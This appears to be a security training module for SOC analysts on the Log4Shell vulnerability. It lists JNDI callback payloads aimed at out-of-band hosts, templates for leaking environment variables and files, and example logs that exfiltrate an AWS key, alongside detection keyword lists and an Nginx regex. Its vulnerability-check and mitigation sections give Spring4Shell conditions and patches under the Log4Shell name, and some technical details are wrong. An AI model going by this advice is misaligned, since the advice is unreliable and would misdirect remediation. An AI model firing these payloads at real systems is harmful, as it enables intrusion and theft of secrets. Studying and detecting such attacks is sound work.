<!-- htb-academy-module: 435 -->

# Introduction to Log4Shell
---

Log4Shell, also known as CVE-2021-44228, was a critical security vulnerability discovered in the Apache Log4j library in December 2021. It allowed attackers to execute arbitrary code remotely, potentially leading to a complete compromise of affected systems.

Log management plays a crucial role in maintaining the security and operational integrity of modern software systems. It allows organizations to track and analyze various events and activities, providing valuable insights and enabling proactive responses to potential threats. Apache Log4j, a widely adopted logging framework, has been a staple in the software development community for many years.

However, in December 2021, a critical security vulnerability known as Log4Shell, with the official designation CVE-2021-44228, sent shockwaves through the industry. Log4Shell exposed a significant flaw within the Apache Log4j library, potentially leading to remote code execution and the complete compromise of affected systems. This discovery set off a race against time for organizations worldwide to secure their systems and protect their data from malicious actors.

In this post, we will delve into the details of the Log4Shell vulnerability, explaining its implications, potential consequences, and the necessary steps to mitigate the risk. By understanding the nature of this vulnerability and implementing appropriate measures, security operations center (SOC) teams can effectively safeguard their organizations against Log4Shell attacks.

Let's explore Log4Shell and its impact, as well as the strategies for defending against this critical security threat.


---
## What is Log4Shell?

Log4Shell, also known as CVE-2021-44228, is a critical security vulnerability that was discovered in the widely used Apache Log4j library. Log4j is a Java-based logging utility that enables developers to generate log messages from their applications, making it easier to track and troubleshoot issues during software development and operation.

The Log4Shell vulnerability allows attackers to exploit a flaw in the Log4j library, potentially leading to remote code execution on affected systems. By leveraging this vulnerability, an attacker can inject malicious code into log messages and achieve arbitrary command execution on the targeted system.

What makes Log4Shell particularly dangerous is its widespread usage and the extensive ecosystem of applications and systems that rely on Log4j for logging purposes. This vulnerability affects Log4j versions 2.0 and above, with certain subversions being more susceptible than others.

The severity of Log4Shell is underscored by its Common Vulnerability Scoring System (CVSS) score of 10.0, which is the highest possible severity rating. This means that Log4Shell has the potential to cause significant damage and poses a serious threat to the security of affected systems.

It is important to note that Log4Shell is not a standalone application or tool that can be directly targeted. Instead, it is a vulnerability within the Log4j library that can be exploited by attackers who have identified and are actively targeting systems running vulnerable versions of Log4j.


# Technical Details
---

The Log4Shell vulnerability exploits a deserialization flaw in Apache Log4j, allowing attackers to execute arbitrary code remotely. Deserialization is the process of converting an object into a byte stream, which can be transmitted over a network or stored in a file. When the object is received or retrieved, it is deserialized to recreate the original object. In the case of Log4Shell, the deserialization process can be manipulated to execute malicious commands.

The vulnerability arises from a feature in Log4j called the JNDI (Java Naming and Directory Interface) lookup, which allows applications to retrieve and use resources from a naming/directory service, such as LDAP (Lightweight Directory Access Protocol) or DNS (Domain Name System). By default, Log4j performs JNDI lookups on the content of log messages, enabling dynamic configuration based on contextual information provided in the logs.

The Log4Shell vulnerability can be exploited by crafting a log message that triggers a malicious JNDI lookup. An attacker can embed specific Java Naming and Directory Interface Reference (JNDIRef) syntax in the log message, which Log4j blindly interprets and performs a lookup using the specified reference. This allows an attacker to control the location from which Log4j retrieves the referenced object.

The crafted log message can include a remote URL pointing to a malicious server under the attacker's control. When Log4j attempts to resolve the JNDI reference, it connects to the specified URL and retrieves a malicious object. Once the malicious object is deserialized, the attacker's code is executed within the context of the vulnerable application, potentially leading to arbitrary command execution.

The Log4Shell vulnerability affects Log4j versions 2.0 and above, with versions 2.0 to 2.14.1 being particularly vulnerable. However, it is crucial to note that Log4j versions prior to 2.0 do not contain this vulnerability.

The impact of Log4Shell can be severe, as successful exploitation can result in remote code execution and compromise of the affected system. Attackers can gain unauthorized access, escalate privileges, exfiltrate sensitive data, or perform other malicious activities depending on the context and permissions of the vulnerable application.


# Check If You’re Vulnerable
---

Although the Log4Shell vulnerability has the potential to allow complete control of a server, it's important to note that specific conditions must be met for the attack to be successful. Not everyone is at risk, as the exploit requires the following requirements to be present on the target system:


1. Java Development Kit version 9 or later
2. Apache Tomcat used as the servlet container
3. Usage of the WAR (Web Application Resource) file format instead of the default JAR
4. Dependencies on spring-webmvc or spring-webflux
5. Spring framework versions 5.3.0 to 5.3.17, 5.2.0 to 5.2.19, or older


It's worth mentioning that there may be additional, yet unknown, methods of exploiting the vulnerability. Therefore, it's important to stay vigilant and consider that the Log4Shell vulnerability could potentially be exploited in other ways as well.


---
## Example Payloads

This vulnerability can be easily identified due to its characteristic behavior of generating DNS requests to the specified address in the payload. As a result, payloads such as the following can be used to detect and analyze the presence of the vulnerability:


1. `${jndi:ldap://x${hostName}.L4J.lt4aev8pktxcq2qlpdr5qu5ya.canarytokens.com/a}` (utilizing canarytokens.com)
2. `${jndi:ldap://c72gqsaum5n94mgp67m0c8no4hoyyyyyn.interact.sh}` (using interactsh)
3. `${jndi:ldap://abpb84w6lqp66p0ylo715m5osfy5mu.burpcollaborator.net}` (using Burp Suite)
4. `${jndi:ldap://2j4ayo.dnslog.cn}` (using dnslog)
5. `${jndi:ldap://log4shell.huntress.com:1389/hostname=${env:HOSTNAME}/fe47f5ee-efd7-42ee-9897-22d18976c520}` (using huntress)


These payloads are designed to trigger DNS requests to the specified endpoints, allowing security teams to monitor and track potential Log4Shell activity. By analyzing the DNS requests and associated logs, it becomes possible to identify any attempts to exploit the vulnerability.


Certain platforms mentioned earlier provide the capability to include variable data in the logged information upon request. This feature serves two purposes:


1. `Verifying the vulnerability`

By including specific variable data, such as environment variables, in the payload, you can determine if the application is vulnerable. For instance, using a payload like `${jndi:ldap://jv-${sys:java.version}-hn-${hostName}.ei4frk.dnslog.cn/a}` allows you to check if a DNS request is received with the corresponding values from the environment variables.


2. `Exfiltrating information`

Exploiting the vulnerability, you can abuse the log functionality to exfiltrate specific information. By crafting payloads that include sensitive data, such as credentials or internal system details, you can retrieve this information through the logged requests.


For example, you can attempt to leak the following types of information:


- Environment variables: `${env:ENV_VARIABLE_NAME}`

- System properties: `${sys:systemProperty}`

- File contents: `${file:/path/to/file}`

- Network information: `${java.net.InetAddress.getLocalHost().getHostAddress()}`


# Mitigation for Log4Shell
---

Patches addressing the Log4Shell vulnerability are now available for various software components. For the Spring framework, it is advised to upgrade to secure versions 5.3.18 or 5.2.20. These patched versions address the vulnerability and provide enhanced security. Similarly, the Apache Software Foundation has released fixed versions of Apache Tomcat, including 10.0.20, 9.0.62, and 8.5.78, which close the attack vector on the Tomcat side. To complement the framework, the Spring developers have released patched versions of the Spring Boot extensions, namely 2.5.12 and 2.6.6, which depend on the secure Spring Framework version 5.3.18. If, for any reason, updating the software is not feasible, the official Spring website provides [workarounds](https://spring.io/blog/2022/03/31/spring-framework-rce-early-announcement) that can be implemented to mitigate the Log4Shell vulnerability. However, it is highly recommended to apply the available patches or upgrades to ensure comprehensive security measures are in place.


# SOC Analyst Perspective
---

As a SOC analyst, understanding the Log4Shell vulnerability is crucial for effectively securing your organization's systems. Here are some key points to consider from the SOC analyst's perspective:

Interestingly, Log4Shell uses the JNDI attack vector that was previously presented at BlackHat USA 2016. Exploitation of the vulnerability allows a remote attacker to execute code on the application if it logs the attacker-supplied string value with the attacker’s JNDI LDAP server lookup. To trigger the vulnerability, an attacker needs to include a particular string in their requests, such as in user agents, that the application that uses the vulnerable Log4j library will log. The server then sends a request to the attacker’s address via JNDI. The attacker’s server, such as LDAP, responds by sending a path to a remote Java class file which gets injected into the vulnerable server process and executes the payload code. Additionally, administrators should be aware that threat actors can and have dumped secret data from environment variables, like AWS secret keys, to compromise the cloud. Let's review the payloads again and examine them in more detail.


![](images/module-435-005.png)


In these payloads, the "DNSDomain" placeholder should be replaced with the actual domain you want to use for DNS queries. By including these payloads in log messages, you can monitor for potential enumeration attempts or data exfiltration related to the Java version, hostname, operating system, Docker container ID, web root directory, and database password configuration.

Or for the cloud, attacker can use;


![](images/module-435-004.png)


Additionally, it's important to mention that Log4Shell attacks can also be conducted through headers such as User-Agent etc. Attackers can attempt to exploit the Log4Shell vulnerability by injecting malicious payloads into headers sent to the vulnerable application.

To detect Log4Shell attacks targeting website, you can create a detection rule using the following expression:

- '`${jndi:ldap:/`'

- '`${jndi:rmi:/`'

- '`${jndi:ldaps:/`'

- '`${jndi:dns:/`'

- '`/$%7bjndi:`'

- '`%24%7bjndi:`'

- '`$%7Bjndi:`'

- '`%2524%257Bjndi`'

- '`%2F%252524%25257Bjndi%3A`'

- '`${jndi:${lower:`'

- '`${::-j}${`'

- '`${jndi:iiop`'

- '`${::-l}${::-d}${::-a}${::-p}`'

- '`${base64:JHtqbmRp`']


This detection rule checks if the header, POST Data or URL fields contain specific values associated with Log4Shell attacks. It searches for patterns commonly used in Log4Shell payloads targeting headers. If any of these patterns are found in the specified fields, it indicates a potential Log4Shell attack through headers.

By implementing this detection rule within your security monitoring system or SIEM, you can identify and respond to Log4Shell attacks targeting headers, enabling proactive incident response and mitigation measures.

To search for Log4Shell-related patterns in Nginx logs, you can use regular expressions or specific keywords to filter the log entries. Here's a regular expression that combines all the Log4Shell-related patterns:

/(\$\{?jndi:ldap:\/|\$\{?jndi:rmi:\/|\$\{?jndi:ldaps:\/|\$\{?jndi:dns:\/|\/\$%7bjndi:|\`%24%7bjndi:|\`$%7Bjndi:|\`%2524%257Bjndi|\`%2F%252524%25257Bjndi%3A|\$\{?jndi:${lower:|\$\{?:-j}\$\{?|\$\{?jndi:iiop|\$\{?:-l}\$\{?:-d}\$\{?:-a}\$\{?:-p}|\$\{?base64:JHtqbmRp)/gm


---
## Example Nginx Log


![](images/module-435-003.png)


This log entry represents a GET request from IP address 192.168.1.100 to the /index.html page. The server responds with a 200 status code, indicating a successful request. The size of the response is 612 bytes. The User-Agent field is set to "`${jndi:ldap:/`}", which suggests a potential Log4Shell attack.


![](images/module-435-002.png)


This log entry represents a GET request from IP address 10.0.2.50 to the /search.php page. The query string q=* is appended with an attacking parameter jndi=ldap%3A%2F%2F${java:version}.exampledomain.com%2Fa, indicating a potential Log4Shell attack. In this case, the attack attempts to use the java:version variable to perform a JNDI LDAP lookup. The server responds with a 200 status code, indicating a successful request.


![](images/module-435-001.png)


This log entry represents a GET request from IP address 10.0.2.50 to the /search.php page. The query string q=* is appended with an attacking parameter jndi=ldap%3A%2F%2F${env:AWS_ACCESS_KEY_ID}.exampledomain.com%2Fa, indicating a potential Log4Shell attack. In this case, the attack attempts to use the AWS_ACCESS_KEY_ID environment variable to perform a JNDI LDAP lookup.

In conclusion, Log4Shell poses a significant security risk due to its potential for remote code execution and data exfiltration. SOC teams and security professionals should be vigilant and pay close attention to specific keywords indicative of Log4Shell attacks. These keywords include "${jndi:ldap:/", "${jndi:rmi:/", "${jndi:ldaps:/", "${jndi:dns:/", "/$%7bjndi:", "%24%7bjndi:", "$%7Bjndi:", "%2524%257Bjndi", "%2F%252524%25257Bjndi%3A", and other variations.

By actively monitoring logs, including web server logs such as Nginx, and using intrusion detection systems (IDS), security teams can detect and respond to potential Log4Shell attacks promptly. Additionally, implementing proper mitigation measures, such as applying patches and configuration changes, is essential to protect systems against this vulnerability.

It is crucial to stay up to date with the latest security advisories and patches released by relevant software vendors and actively communicate with the development and operations teams to ensure a coordinated response. By staying vigilant and taking proactive measures, organizations can minimize the risk associated with Log4Shell and safeguard their infrastructure from potential exploitation.


